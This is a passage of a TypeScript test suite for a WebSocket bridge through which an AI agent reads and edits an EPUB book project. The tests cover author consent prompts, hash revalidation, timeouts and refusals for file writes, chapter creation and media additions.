      const { ctx, setWorkspaceId } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      writesToggle(ctx.mountEl).click();
      setWorkspaceId('ws-2'); // no projectChanged() call: the write-time check is the backstop
      socket.onmessage?.({ data: cssWrite(1, 'x', await sha256('body { color: red }')) });
      await waitFor(() => buttons(ctx.mountEl).some(b => b.textContent === 'Allow once'));
      expect(ctx.writeTextFile).not.toHaveBeenCalled();
      expect(writesToggle(ctx.mountEl).textContent).toBe('Writes: ask');
    });
  });

  it('a session grant is not bounded by write count or by age', async () => {
    const { ctx } = makeContext();
    start(ctx);
    const socket = FakeWebSocket.last!;
    socket.open();
    const send = (id: number, text: string, expectedHash: string) =>
      socket.onmessage?.({
        data: JSON.stringify({
          id,
          tool: 'write_file',
          params: { path: 'OEBPS/Styles/page.css', text, expectedHash },
        }),
      });
    send(1, 'w0', await sha256('body { color: red }'));
    await waitFor(() =>
      [...ctx.mountEl.querySelectorAll('button')].some(b => b.textContent === 'Allow this session')
    );
    [...ctx.mountEl.querySelectorAll('button')]
      .find(b => b.textContent === 'Allow this session')!
      .click();
    await waitFor(() => socket.sent.filter(s => s.includes('"written"')).length === 1);
    // Well past the old twenty-write cap, with the clock pushed past the old
    // ten-minute age bound between writes: still no prompt.
    const realNow = Date.now;
    let clock = realNow();
    vi.spyOn(Date, 'now').mockImplementation(() => clock);
    try {
      for (let i = 1; i <= 25; i++) {
        clock += 15 * 60 * 1000;
        send(i + 1, `w${i}`, await sha256(`w${i - 1}`));
        await waitFor(() => socket.sent.filter(s => s.includes('"written"')).length === i + 1);
      }
    } finally {
      vi.mocked(Date.now).mockRestore();
    }
    expect(
      [...ctx.mountEl.querySelectorAll('button')].filter(b => b.textContent === 'Allow once')
    ).toHaveLength(0);
    expect(ctx.writeTextFile).toHaveBeenCalledTimes(26);
  });

  it('Deny refuses the write and nothing is written', async () => {
    const { ctx } = makeContext();
    start(ctx);
    const socket = FakeWebSocket.last!;
    socket.open();
    socket.onmessage?.({
      data: JSON.stringify({
        id: 1,
        tool: 'write_file',
        params: {
          path: 'OEBPS/Styles/page.css',
          text: 'x',
          expectedHash: await sha256('body { color: red }'),
        },
      }),
    });
    await waitFor(() =>
      [...ctx.mountEl.querySelectorAll('button')].some(b => b.textContent === 'Deny')
    );
    [...ctx.mountEl.querySelectorAll('button')].find(b => b.textContent === 'Deny')!.click();
    await waitFor(() => socket.sent.some(s => s.includes('denied')));
    const response = JSON.parse(socket.sent[socket.sent.length - 1]);
    expect(response).toMatchObject({ id: 1, ok: false });
    expect(ctx.writeTextFile).not.toHaveBeenCalled();
  });

  it('an unanswered prompt times out as its own error, not a denial', async () => {
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'], shouldAdvanceTime: true });
    try {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      socket.onmessage?.({
        data: JSON.stringify({
          id: 1,
          tool: 'write_file',
          params: {
            path: 'OEBPS/Styles/page.css',
            text: 'x',
            expectedHash: await sha256('body { color: red }'),
          },
        }),
      });
      await waitFor(() =>
        [...ctx.mountEl.querySelectorAll('button')].some(b => b.textContent === 'Allow once')
      );
      vi.advanceTimersByTime(90_000);
      await waitFor(() => socket.sent.some(s => s.includes('no answer')));
      const response = JSON.parse(socket.sent[socket.sent.length - 1]);
      expect(response).toMatchObject({ id: 1, ok: false });
      expect(response.error).not.toContain('denied');
      expect(ctx.mountEl.textContent).toContain('timed out, no answer');
      expect(ctx.writeTextFile).not.toHaveBeenCalled();
    } finally {
      vi.useRealTimers();
    }
  });

  it('an unanswered code review times out as its own error, not a denial', async () => {
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'], shouldAdvanceTime: true });
    try {
      // Like the app's dialog: an abort resolves 'deny'. The timeout must still
      // reach the agent as a timeout.
      const { ctx } = makeContext({
        reviewWrite: vi.fn(
          (request: Record<string, unknown>) =>
            new Promise<'deny'>(resolve =>
              (request.signal as AbortSignal).addEventListener('abort', () => resolve('deny'))
            )
        ),
      });
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      socket.onmessage?.({
        data: JSON.stringify({
          id: 1,
          tool: 'write_file',
          params: {
            path: 'OEBPS/Scripts/clip-player.js',
            text: '// changed',
            expectedHash: await sha256('// player'),
          },
        }),
      });
      await waitFor(() => ctx.reviewWrite.mock.calls.length > 0);
      vi.advanceTimersByTime(90_000);
      await waitFor(() => socket.sent.some(s => s.includes('no answer')));
      const response = JSON.parse(socket.sent[socket.sent.length - 1]);
      expect(response).toMatchObject({ id: 1, ok: false });
      expect(response.error).not.toContain('denied');
      expect(ctx.writeTextFile).not.toHaveBeenCalled();
    } finally {
      vi.useRealTimers();
    }
  });

  it('refuses without consent UI: bad path, missing file, stale hash, dirty editor', async () => {
    const { ctx } = makeContext({ isFileDirty: vi.fn(() => true) });
    start(ctx);
    const socket = FakeWebSocket.last!;
    socket.open();
    const goodHash = await sha256('body { color: red }');
    const cases: Array<[object, string]> = [
      [{ path: 'OEBPS/Text/ch1.xhtml', text: 'x', expectedHash: goodHash }, 'not writable'],
      [{ path: 'OEBPS/Styles/missing.css', text: 'x', expectedHash: goodHash }, 'does not exist'],
      [{ path: 'OEBPS/Styles/page.css', text: 'x', expectedHash: 'deadbeef' }, 'does not match'],
      [{ path: 'OEBPS/Styles/page.css', text: 'x', expectedHash: goodHash }, 'unsaved changes'],
    ];
    for (const [params, fragment] of cases) {
      const response = (await socket.receive({ id: 9, tool: 'write_file', params })) as {
        ok: boolean;
        error: string;
      };
      expect(response.ok, fragment).toBe(false);
      expect(response.error).toContain(fragment);
    }
    // none of the refusals rendered a consent prompt
    expect(
      [...ctx.mountEl.querySelectorAll('button')].filter(b => b.textContent === 'Allow once')
    ).toHaveLength(0);
    expect(ctx.writeTextFile).not.toHaveBeenCalled();
  });

  it('revalidates after consent: a file edited during the prompt is refused', async () => {
    const { ctx, setCss } = makeContext();
    start(ctx);
    const socket = FakeWebSocket.last!;
    socket.open();
    socket.onmessage?.({
      data: JSON.stringify({
        id: 1,
        tool: 'write_file',
        params: {
          path: 'OEBPS/Styles/page.css',
          text: 'agent version',
          expectedHash: await sha256('body { color: red }'),
        },
      }),
    });
    await waitFor(() =>
      [...ctx.mountEl.querySelectorAll('button')].some(b => b.textContent === 'Allow once')
    );
    // the author edits the file while the prompt sits open
    setCss('author version');
    [...ctx.mountEl.querySelectorAll('button')].find(b => b.textContent === 'Allow once')!.click();
    await waitFor(() => socket.sent.some(s => s.includes('does not match')));
    expect(ctx.writeTextFile).not.toHaveBeenCalled();
  });

  it('revalidates after consent: a project switch during the prompt is refused', async () => {
    const { ctx, setWorkspaceId } = makeContext();
    start(ctx);
    const socket = FakeWebSocket.last!;
    socket.open();
    socket.onmessage?.({
      data: JSON.stringify({
        id: 1,
        tool: 'write_file',
        params: {
          path: 'OEBPS/Styles/page.css',
          text: 'x',
          expectedHash: await sha256('body { color: red }'),
        },
      }),
    });
    await waitFor(() =>
      [...ctx.mountEl.querySelectorAll('button')].some(b => b.textContent === 'Allow once')
    );
    setWorkspaceId('ws-2');
    [...ctx.mountEl.querySelectorAll('button')].find(b => b.textContent === 'Allow once')!.click();
    await waitFor(() => socket.sent.some(s => s.includes('project changed')));
    expect(ctx.writeTextFile).not.toHaveBeenCalled();
  });

  it('a disconnect cancels the open consent prompt without writing', async () => {
    const { ctx } = makeContext();
    start(ctx);
    const socket = FakeWebSocket.last!;
    socket.open();
    socket.onmessage?.({
      data: JSON.stringify({
        id: 1,
        tool: 'write_file',
        params: {
          path: 'OEBPS/Styles/page.css',
          text: 'x',
          expectedHash: await sha256('body { color: red }'),
        },
      }),
    });
    await waitFor(() =>
      [...ctx.mountEl.querySelectorAll('button')].some(b => b.textContent === 'Allow once')
    );
    socket.close();
    // the prompt's action buttons are gone; nothing was written; no crash
    await waitFor(
      () => ![...ctx.mountEl.querySelectorAll('button')].some(b => b.textContent === 'Allow once')
    );
    await tick();
    expect(ctx.writeTextFile).not.toHaveBeenCalled();
    // the feed says why the prompt closed, not that the author denied it
    expect(ctx.mountEl.textContent).toContain('cancelled, connection closed');
  });

  it('writes binary via base64 and enforces the size limit up front', async () => {
    const { ctx } = makeContext();
    start(ctx);
    const socket = FakeWebSocket.last!;
    socket.open();
    // size limit refused before any prompt
    const big = await socket.receive({
      id: 1,
      tool: 'write_file',
      params: {
        path: 'OEBPS/Styles/page.css',
        text: 'x'.repeat(2 * 1024 * 1024 + 1),
        expectedHash: 'irrelevant',
      },
    });
    expect(big).toMatchObject({ id: 1, ok: false });
    // binary write with consent
    const mp3Bytes = new Uint8Array([0, 1, 2, 0]);
    const digest = await crypto.subtle.digest('SHA-256', mp3Bytes);
    const mp3Hash = [...new Uint8Array(digest)].map(b => b.toString(16).padStart(2, '0')).join('');
    socket.onmessage?.({
      data: JSON.stringify({
        id: 2,
        tool: 'write_file',
        params: { path: 'OEBPS/audio.mp3', base64: 'AAECAA==', expectedHash: mp3Hash },
      }),
    });
    await waitFor(() =>
      [...ctx.mountEl.querySelectorAll('button')].some(b => b.textContent === 'Allow once')
    );
    [...ctx.mountEl.querySelectorAll('button')].find(b => b.textContent === 'Allow once')!.click();
    await waitFor(() => socket.sent.some(s => s.includes('"written"')));
    expect(ctx.writeBinaryFile).toHaveBeenCalledWith(
      'OEBPS/audio.mp3',
      new Uint8Array([0, 1, 2, 0]),
      'ws-1'
    );
    expect(ctx.writeTextFile).not.toHaveBeenCalled();
  });

  describe('edit_file', () => {
    const edit = (old_str: string, new_str: string) => ({ old_str, new_str });
    const buttons = (el: HTMLElement) => [...el.querySelectorAll('button')];

    it('applyEdits: in order, each against the text the earlier edits left', () => {
      expect(applyEdits('one two three', [edit('one', '1'), edit('1 two', 'x')])).toBe('x three');
      expect(applyEdits('a\nb\nc', [edit('b\n', '')])).toBe('a\nc');
    });

    it('applyEdits: a miss, a repeat or an empty edit throws without quoting the text', () => {
      expect(() => applyEdits('secret text', [edit('absent', 'x')])).toThrow(
        /edit 1 of 1: old_str was not found — nothing was written/
      );
      expect(() => applyEdits('ab', [edit('a', 'c'), edit('a', 'd')])).toThrow(
        /edit 2 of 2: old_str was not found in the text the earlier edits left/
      );
      const repeat = () => applyEdits('x\ny\nx\n', [edit('x', 'z')]);
      expect(repeat).toThrow(/occurs 2 times \(lines 1, 3\)/);
      expect(repeat).not.toThrow(/y/);
      expect(() => applyEdits('x', [])).toThrow(/edits required/);
      expect(() => applyEdits('x', [edit('', 'y')])).toThrow(/old_str is empty/);
      expect(() => applyEdits('x', [edit('x', 'x')])).toThrow(/same as old_str/);
      expect(() => applyEdits('x', [edit('x', 'y'), edit('y', 'x')])).toThrow(
        /leave the file unchanged/
      );
      expect(() => applyEdits('x', [{ old_str: 'x' }])).toThrow(/must both be strings/);
    });

    it('lands the full new text through the write path, after the same prompt', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const before = socket.sent.length;
      socket.onmessage?.({
        data: JSON.stringify({
          id: 1,
          tool: 'edit_file',
          params: {
            path: 'OEBPS/Styles/page.css',
            edits: [edit('red', 'blue')],
            expectedHash: await sha256('body { color: red }'),
          },
        }),
      });
      await waitFor(() => buttons(ctx.mountEl).some(b => b.textContent === 'Allow once'));
      buttons(ctx.mountEl)
        .find(b => b.textContent === 'Allow once')!
        .click();
      await waitFor(() => socket.sent.length > before);
      expect(JSON.parse(socket.sent[socket.sent.length - 1])).toMatchObject({
        id: 1,
        ok: true,
        result: {
          written: true,
          verified: true,
          edits: 1,
          hash: await sha256('body { color: blue }'),
        },
      });
      expect(ctx.writeTextFile).toHaveBeenCalledWith(
        'OEBPS/Styles/page.css',
        'body { color: blue }',
        'ws-1'
      );
      const items = [...ctx.mountEl.querySelectorAll('li')].map(li => li.textContent);
      expect(items.some(t => t?.includes('edited OEBPS/Styles/page.css (1 edit, 20 bytes'))).toBe(
        true
      );
    });

    it('a miss asks nothing and writes nothing', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const response = await socket.receive({
        id: 1,
        tool: 'edit_file',
        params: {
          path: 'OEBPS/Styles/page.css',
          edits: [edit('green', 'blue')],
          expectedHash: await sha256('body { color: red }'),
        },
      });
      expect(response).toMatchObject({ id: 1, ok: false });
      expect((response as { error: string }).error).toContain('edit 1 of 1');
      expect(buttons(ctx.mountEl).some(b => b.textContent === 'Allow once')).toBe(false);
      expect(ctx.writeTextFile).not.toHaveBeenCalled();
    });

    it('refuses a stale hash', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const response = await socket.receive({
        id: 1,
        tool: 'edit_file',
        params: {
          path: 'OEBPS/Styles/page.css',
          edits: [edit('red', 'blue')],
          expectedHash: await sha256('body { color: green }'),
        },
      });
      expect(response).toMatchObject({ ok: false });
      expect((response as { error: string }).error).toContain('expected_hash does not match');
      expect(ctx.writeTextFile).not.toHaveBeenCalled();
    });

    it('a script edit is reviewed as a diff of the whole file', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const response = await socket.receive({
        id: 1,
        tool: 'edit_file',
        params: {
          path: 'SOURCE/scripts/transformDom.js',
          edits: [edit('return document', 'return document /* edited */')],
          expectedHash: await sha256('function transformDOM(document) { return document }'),
        },
      });
      expect(response).toMatchObject({ ok: true });
      expect(ctx.reviewWrite.mock.calls[0][0]).toMatchObject({
        path: 'SOURCE/scripts/transformDom.js',
        current: 'function transformDOM(document) { return document }',
        incoming: 'function transformDOM(document) { return document /* edited */ }',
      });
    });

    it('refuses a file that is not valid UTF-8, rather than rewriting its bytes', async () => {
      const bad = new Uint8Array([0x61, 0xff, 0x62]);
      const workspace = fakeDir({
        OEBPS: fakeDir({ Styles: fakeDir({ 'odd.css': fakeFile(bad) }) }),
      });
      const { ctx } = makeContext({ getWorkspaceDir: async () => workspace });
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const digest = await crypto.subtle.digest('SHA-256', bad);
      const hash = [...new Uint8Array(digest)].map(b => b.toString(16).padStart(2, '0')).join('');
      const response = await socket.receive({
        id: 1,
        tool: 'edit_file',
        params: { path: 'OEBPS/Styles/odd.css', edits: [edit('a', 'c')], expectedHash: hash },
      });
      expect(response).toMatchObject({ ok: false });
      expect((response as { error: string }).error).toContain('not a UTF-8 text file');
      expect(ctx.writeTextFile).not.toHaveBeenCalled();
    });

    it('a ranged read returns those lines with the whole file’s hash', async () => {
      const text = 'one\ntwo\nthree\nfour';
      const workspace = fakeDir({
        SOURCE: fakeDir({ text: fakeDir({ 'ch.txt': fakeFile(text) }) }),
      });
      const { ctx } = makeContext({ getWorkspaceDir: async () => workspace });
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const read = await socket.receive({
        id: 1,
        tool: 'read_file',
        params: { path: 'SOURCE/text/ch.txt', offset: 2, limit: 2 },
      });
      expect(read).toMatchObject({
        ok: true,
        result: { text: 'two\nthree', offset: 2, lines: 4, hash: await sha256(text) },
      });
      const full = await socket.receive({
        id: 2,
        tool: 'read_file',
        params: { path: 'SOURCE/text/ch.txt' },
      });
      expect((full as { result: object }).result).toEqual({
        text,
        size: text.length,
        hash: await sha256(text),
      });
      const wrong = await socket.receive({
        id: 3,
        tool: 'read_file',
        params: { path: 'SOURCE/text/ch.txt', offset: 0 },
      });
      expect((wrong as { error: string }).error).toContain('offset must be a whole number');
    });
  });

  describe('create_chapter', () => {
    const buttons = (ctx: { mountEl: HTMLElement }, label: string) =>
      [...ctx.mountEl.querySelectorAll('button')].filter(b => b.textContent === label);

    it('asks, then adds the chapter through the app with the request as given', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const reply = socket.receive({
        id: 1,
        tool: 'create_chapter',
        params: { id: 'emma-arrival', title: 'Emma', after: 'chapter01', text: 'Emma came.' },
      });
      await waitFor(() => buttons(ctx, 'Allow once').length === 1);
      expect(ctx.mountEl.textContent).toContain(
        'agent wants to add chapter emma-arrival after chapter01'
      );
      expect(ctx.createChapter).not.toHaveBeenCalled();
      buttons(ctx, 'Allow once')[0].click();
      expect(await reply).toMatchObject({
        id: 1,
        ok: true,
        result: {
          created: true,
          id: 'emma-arrival',
          after: 'chapter01',
          sourcePath: 'SOURCE/text/emma-arrival.txt',
        },
      });
      expect(ctx.createChapter).toHaveBeenCalledWith(
        { id: 'emma-arrival', title: 'Emma', after: 'chapter01', linear: true, text: 'Emma came.' },
        'ws-1'
      );
      const items = [...ctx.mountEl.querySelectorAll('li')].map(li => li.textContent);
      expect(items).toContain('created chapter emma-arrival after chapter01');
    });

    it('a session grant covers it, as it covers prose writes', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      buttons(ctx, 'Writes: ask')[0].click();
      const reply = await socket.receive({
        id: 1,
        tool: 'create_chapter',
        params: { id: 'notes', linear: false },
      });
      expect(reply).toMatchObject({ ok: true, result: { id: 'notes', linear: false } });
      expect(buttons(ctx, 'Allow once')).toHaveLength(0);
    });

    it('is refused without a prompt while track changes is on', async () => {
      const { ctx, setReviewMode } = makeContext();
      setReviewMode(true);
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const reply = await socket.receive({ id: 1, tool: 'create_chapter', params: { id: 'x' } });
      expect(reply).toMatchObject({ ok: false });
      expect((reply as { error: string }).error).toContain('track changes is on');
      expect(ctx.checkNewChapter).not.toHaveBeenCalled();
      expect(buttons(ctx, 'Allow once')).toHaveLength(0);
    });

    it("passes the app's refusal back without a prompt", async () => {
      const { ctx } = makeContext({
        checkNewChapter: vi.fn(async () => {
          throw new Error('the id "chapter01" is already used in this book — choose another');
        }),
      });
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const reply = await socket.receive({
        id: 1,
        tool: 'create_chapter',
        params: { id: 'chapter01' },
      });
      expect((reply as { error: string }).error).toContain('already used');
      expect(buttons(ctx, 'Allow once')).toHaveLength(0);
      expect(ctx.createChapter).not.toHaveBeenCalled();
    });

    it('rejects a missing id before asking the app', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const reply = await socket.receive({ id: 1, tool: 'create_chapter', params: { text: 'x' } });
      expect((reply as { error: string }).error).toBe('id required');
      expect(ctx.checkNewChapter).not.toHaveBeenCalled();
    });

    it('a denial adds nothing', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const reply = socket.receive({ id: 1, tool: 'create_chapter', params: { id: 'x' } });
      await waitFor(() => buttons(ctx, 'Deny').length === 1);
      buttons(ctx, 'Deny')[0].click();
      expect((await reply) as { error: string }).toMatchObject({
        ok: false,
        error: 'the author refused this chapter',
      });
      expect(ctx.createChapter).not.toHaveBeenCalled();
    });
  });

  describe('activity ring', () => {
    const ring = (ctx: { mountEl: HTMLElement }) =>
      (ctx.mountEl.firstElementChild as HTMLElement).dataset.activity;
    const pill = (ctx: { mountEl: HTMLElement }) =>
      ctx.mountEl.querySelector('button')!.textContent;

    it('shows working, with the action in the present tense, until 15 s after the last call', async () => {
      vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'], shouldAdvanceTime: true });
      try {
        let release!: () => void;
        const gate = new Promise<void>(resolve => (release = resolve));
        const { ctx } = makeContext({
          getChecks: async () => {
            await gate;
            return { chapterId: 'ch-1' };
          },
        });
        start(ctx);
        const socket = FakeWebSocket.last!;
        socket.open();
        expect(ring(ctx)).toBe('idle');
        const reply = socket.receive({ id: 1, tool: 'get_checks', params: {} });
        expect(ring(ctx)).toBe('working');
        expect(pill(ctx)).toContain('agent: running checks…');
        release();
        await reply;
        expect(pill(ctx)).toContain('agent: read validation checks');
        expect(ring(ctx)).toBe('working');
        vi.advanceTimersByTime(14_000);
        expect(ring(ctx)).toBe('working');
        vi.advanceTimersByTime(1_500);
        expect(ring(ctx)).toBe('idle');
      } finally {
        vi.useRealTimers();
      }
    });

    it('shows waiting while a prompt is open, and clears on disconnect', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      socket.onmessage?.({
        data: JSON.stringify({ id: 1, tool: 'create_chapter', params: { id: 'x' } }),
      });
      await waitFor(() => ring(ctx) === 'waiting');
      expect(pill(ctx)).toContain('agent: adding chapter x…');
      socket.close();
      expect(ring(ctx)).toBe('idle');
    });
  });

  describe('show, render, package, validate', () => {
    async function connected(overrides: Record<string, unknown> = {}) {
      const made = makeContext(overrides);
      start(made.ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      return { ...made, socket };
    }

    it('shows a chapter without a prompt and logs it', async () => {
      const { ctx, socket } = await connected();
      const reply = await socket.receive({
        id: 1,
        tool: 'show_chapter',
        params: { id: 'chapter02' },
      });
      expect(reply).toMatchObject({ ok: true, result: { chapterId: 'chapter02', rendered: true } });
      expect(ctx.mountEl.textContent).toContain('showed chapter chapter02');
      const missing = await socket.receive({ id: 2, tool: 'show_chapter', params: {} });
      expect(missing).toMatchObject({ ok: false, error: 'id required' });
    });

    it('renders all chapters, or the ids given, and counts failures in the feed', async () => {
      const { ctx, socket } = await connected({
        renderChapters: vi.fn(async () => [
          { id: 'a', status: 'rendered', ms: 5 },
          { id: 'b', status: 'failed', error: 'text: boom' },
        ]),
      });
      const all = await socket.receive({ id: 1, tool: 'render', params: {} });
      expect(ctx.renderChapters).toHaveBeenCalledWith(undefined);
      expect(all).toMatchObject({
        ok: true,
        result: { chapters: [{ id: 'a' }, { id: 'b', error: 'text: boom' }] },
      });
      expect(ctx.mountEl.textContent).toContain('rendered 1 chapter, 1 failed');
      await socket.receive({ id: 2, tool: 'render', params: { ids: ['b'] } });
      expect(ctx.renderChapters).toHaveBeenLastCalledWith(['b']);
      const bad = await socket.receive({ id: 3, tool: 'render', params: { ids: 'b' } });
      expect(bad).toMatchObject({ ok: false, error: 'ids must be a list of chapter ids' });
    });

    it('packages and returns the filename', async () => {
      const { socket } = await connected();
      const reply = await socket.receive({ id: 1, tool: 'package', params: {} });
      expect(reply).toMatchObject({ ok: true, result: { filename: 'bulletin.epub' } });
    });

    it("validates and returns the report's own fields", async () => {
      const { ctx, socket } = await connected();
      const reply = (await socket.receive({ id: 1, tool: 'validate', params: {} })) as {
        result: Record<string, unknown>;
      };
      expect(reply.result).toEqual({
        filename: 'bulletin.epub',
        timestamp: 1,
        isValid: false,
        errorCount: 1,
        warningCount: 0,
        messages: [{ level: 'error', id: 'RSC-007', message: 'missing file' }],
      });
      expect(ctx.mountEl.textContent).toContain('validated bulletin.epub: 1 errors, 0 warnings');
    });

    it('passes the plugin-off refusal through', async () => {
      const { socket } = await connected({
        validatePackage: vi.fn(async () => {
          throw new Error('validation needs the publishing plugin, which is off');
        }),
      });
      const reply = await socket.receive({ id: 1, tool: 'validate', params: {} });
      expect(reply).toMatchObject({
        ok: false,
        error: 'validation needs the publishing plugin, which is off',
      });
    });
  });

  describe('media from disk', () => {
    const buttons = (ctx: { mountEl: HTMLElement }, label: string) =>
      [...ctx.mountEl.querySelectorAll('button')].filter(b => b.textContent === label);
    const jpeg = btoa(String.fromCharCode(0xff, 0xd8, 0xff));

    it('a folder is allowed only by the author, and the write grant does not cover it', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      buttons(ctx, 'Writes: ask')[0].click();
      const reply = socket.receive({
        id: 1,
        tool: 'allow_media_folder',
        params: { path: '/Users/a/portraits', name: 'portraits' },
      });
      await waitFor(() => buttons(ctx, 'Allow').length === 1);
      expect(ctx.mountEl.textContent).toContain(
        'add media from the folder portraits (/Users/a/portraits)'
      );
      expect(buttons(ctx, 'Allow this session')).toHaveLength(0);
      buttons(ctx, 'Allow')[0].click();
      expect(await reply).toMatchObject({
        ok: true,
        result: { allowed: true, path: '/Users/a/portraits' },
      });
    });

    it('a refused folder is an error the agent sees', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const reply = socket.receive({ id: 1, tool: 'allow_media_folder', params: { path: '/x' } });
      await waitFor(() => buttons(ctx, 'Deny').length === 1);
      buttons(ctx, 'Deny')[0].click();
      expect(await reply).toMatchObject({
        ok: false,
        error: 'the author did not allow this folder',
      });
    });

    it('asks before adding a new file, then reports where it landed', async () => {
      const { ctx } = makeContext();
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const reply = socket.receive({
        id: 1,
        tool: 'add_media',
        params: { filename: 'emma.jpg', base64: jpeg, source: '/Users/a/portraits/emma.jpg' },
      });
      await waitFor(() => buttons(ctx, 'Allow once').length === 1);
      expect(ctx.mountEl.textContent).toContain(
        'agent wants to add Images/emma.jpg from /Users/a/portraits/emma.jpg (3 bytes)'
      );
      buttons(ctx, 'Allow once')[0].click();
      expect(await reply).toMatchObject({
        ok: true,
        result: { href: 'Images/emma.jpg', status: 'added', fromChapter: '../Images/emma.jpg' },
      });
      const [request, workspaceId] = (ctx.addMedia as ReturnType<typeof vi.fn>).mock.calls[0];
      expect(workspaceId).toBe('ws-1');
      expect([...(request as { bytes: Uint8Array }).bytes]).toEqual([0xff, 0xd8, 0xff]);
    });

    it('identical bytes are reported unchanged with no prompt and no add', async () => {
      const { ctx } = makeContext({
        checkMedia: vi.fn(async () => ({
          href: 'Images/emma.jpg',
          mediaType: 'image/jpeg',
          status: 'identical',
          fromChapter: '../Images/emma.jpg',
        })),
      });
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const reply = await socket.receive({
        id: 1,
        tool: 'add_media',
        params: { filename: 'emma.jpg', base64: jpeg },
      });
      expect(reply).toMatchObject({
        ok: true,
        result: { status: 'unchanged', href: 'Images/emma.jpg' },
      });
      expect(ctx.addMedia).not.toHaveBeenCalled();
    });

    it('different bytes need overwrite, and an overwrite is asked even under a session grant', async () => {
      const changed = vi.fn(async () => ({
        href: 'Images/emma.jpg',
        mediaType: 'image/jpeg',
        status: 'changed',
        fromChapter: '../Images/emma.jpg',
      }));
      const { ctx } = makeContext({ checkMedia: changed });
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      buttons(ctx, 'Writes: ask')[0].click();
      const refused = await socket.receive({
        id: 1,
        tool: 'add_media',
        params: { filename: 'emma.jpg', base64: jpeg },
      });
      expect((refused as { error: string }).error).toContain('pass overwrite: true');
      const reply = socket.receive({
        id: 2,
        tool: 'add_media',
        params: { filename: 'emma.jpg', base64: jpeg, overwrite: true },
      });
      await waitFor(() => buttons(ctx, 'Replace').length === 1);
      buttons(ctx, 'Replace')[0].click();
      expect(await reply).toMatchObject({ ok: true, result: { status: 'replaced' } });
    });

    it('is refused without a prompt while track changes is on', async () => {
      const { ctx, setReviewMode } = makeContext();
      setReviewMode(true);
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const reply = await socket.receive({
        id: 1,
        tool: 'add_media',
        params: { filename: 'a.jpg', base64: jpeg },
      });
      expect((reply as { error: string }).error).toContain('track changes is on');
      expect(ctx.checkMedia).not.toHaveBeenCalled();
    });

    it('refuses when the book changed while the prompt was open', async () => {
      let calls = 0;
      const { ctx } = makeContext({
        checkMedia: vi.fn(async () => ({
          href: calls++ === 0 ? 'Images/emma.jpg' : 'Images/emma-1.jpg',
          mediaType: 'image/jpeg',
          status: 'new',
          fromChapter: '',
        })),
      });
      start(ctx);
      const socket = FakeWebSocket.last!;
      socket.open();
      const reply = socket.receive({
        id: 1,
        tool: 'add_media',
        params: { filename: 'emma.jpg', base64: jpeg },
      });
      await waitFor(() => buttons(ctx, 'Allow once').length === 1);
      buttons(ctx, 'Allow once')[0].click();
      expect((await reply) as { error: string }).toMatchObject({
        ok: false,
        error: 'the book changed while the request was pending — nothing was added',
      });
      expect(ctx.addMedia).not.toHaveBeenCalled();
    });
  });

  it('parks at disconnected on an unexpected close — no reconnect attempt', () => {
    const { ctx, statuses } = makeContext();
    start(ctx);
    const socket = FakeWebSocket.last!;
    socket.open();
    socket.close();
    expect(statuses[statuses.length - 1][0]).toBe('disconnected');
    // overlay stays mounted (parked), and no new socket was created
    expect(ctx.mountEl.children.length).toBe(1);
    expect(FakeWebSocket.last).toBe(socket);
  });
});
